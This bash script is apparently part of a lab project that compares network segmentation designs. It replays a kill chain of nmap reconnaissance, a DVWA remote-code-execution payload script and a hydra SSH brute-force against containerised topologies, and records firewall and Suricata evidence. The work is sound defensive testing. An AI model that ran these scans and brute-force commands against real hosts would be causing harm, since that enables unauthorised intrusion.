#!/usr/bin/env bash
# The single continuous kill chain replayed byte-for-byte against every
# topology: recon -> web exploitation (initial foothold) -> lateral
# movement attempt -> admin brute-force. See ARCHITECTURE.md §5 and
# docs/target-app-choice.md.
#
# Usage: ./kill_chain.sh <t1|t2|t3>
#
# Writes evidence/<flat|segmented|hardened>/kill_chain/*.log plus firewall
# counter and Suricata alert snapshots taken immediately before and after
# the run, so every claim in results/ traces back to a real captured file.
set -uo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")"
source lib/common.sh "$@"

DIR="$(ensure_evidence_dir kill_chain)"
RUN_LOG="$DIR/run.log"
: > "$RUN_LOG"
log() { echo "$*" | tee -a "$RUN_LOG"; }

log "Kill chain run against T=$TOPO ($TOPO_NAME) — started $(date -u +%Y-%m-%dT%H:%M:%SZ)"

snapshot_fw_counters "before kill chain" "$DIR/fw_counters_before.txt"
snapshot_suricata_alerts "$DIR/suricata_alerts_before.txt"

# --- Step 1: Recon --------------------------------------------------------
banner "STEP 1/4 — RECON (nmap from attacker, external position)" | tee -a "$RUN_LOG"
{
    echo "\$ nmap -Pn -T4 --top-ports 20 172.20.1.10 172.20.1.11 172.20.1.12 (public zone)"
    docker exec "$ATTACKER" nmap -Pn -T4 --top-ports 20 --max-retries 1 172.20.1.10 172.20.1.11 172.20.1.12 2>&1
    echo
    echo "\$ nmap -Pn -T4 --top-ports 20 172.20.2.11 172.20.2.12 172.20.3.10 172.20.4.10 (app/admin/vpn zones — should be far less visible from here)"
    docker exec "$ATTACKER" nmap -Pn -T4 --top-ports 20 --max-retries 1 172.20.2.11 172.20.2.12 172.20.3.10 172.20.4.10 2>&1
} >> "$RUN_LOG" 2>&1
tail -40 "$RUN_LOG"

# --- Steps 2 & 3: web exploitation + lateral movement (real RCE) ---------
banner "STEP 2-3/4 — WEB EXPLOITATION (real DVWA RCE) + LATERAL MOVEMENT PROBE" | tee -a "$RUN_LOG"
docker cp payloads/dvwa_exploit_chain.sh "$ATTACKER":/tmp/dvwa_exploit_chain.sh
docker exec "$ATTACKER" chmod +x /tmp/dvwa_exploit_chain.sh
docker exec "$ATTACKER" /tmp/dvwa_exploit_chain.sh >> "$RUN_LOG" 2>&1 || log "(exploit chain script exited non-zero — see log, this can be normal if a probe legitimately timed out)"
tail -30 "$RUN_LOG"

# --- Step 4: Admin brute-force (external attacker position) --------------
banner "STEP 4/4 — ADMIN BRUTE-FORCE (attacker -> admin-bastion:22, external position)" | tee -a "$RUN_LOG"
docker cp wordlists/admin_users.txt "$ATTACKER":/tmp/admin_users.txt
docker cp wordlists/admin_passwords.txt "$ATTACKER":/tmp/admin_passwords.txt
{
    echo "\$ hydra -L admin_users.txt -P admin_passwords.txt -t 4 ssh://172.20.3.10 (60s bound)"
    docker exec "$ATTACKER" timeout 60 hydra -L /tmp/admin_users.txt -P /tmp/admin_passwords.txt -t 4 -f ssh://172.20.3.10 2>&1
    echo "hydra exit code: $?"
} >> "$RUN_LOG" 2>&1 || true
tail -20 "$RUN_LOG"

snapshot_fw_counters "after kill chain" "$DIR/fw_counters_after.txt"
snapshot_suricata_alerts "$DIR/suricata_alerts_after.txt"

log ""
log "Kill chain run against T=$TOPO ($TOPO_NAME) — finished $(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "Evidence written to: $DIR"
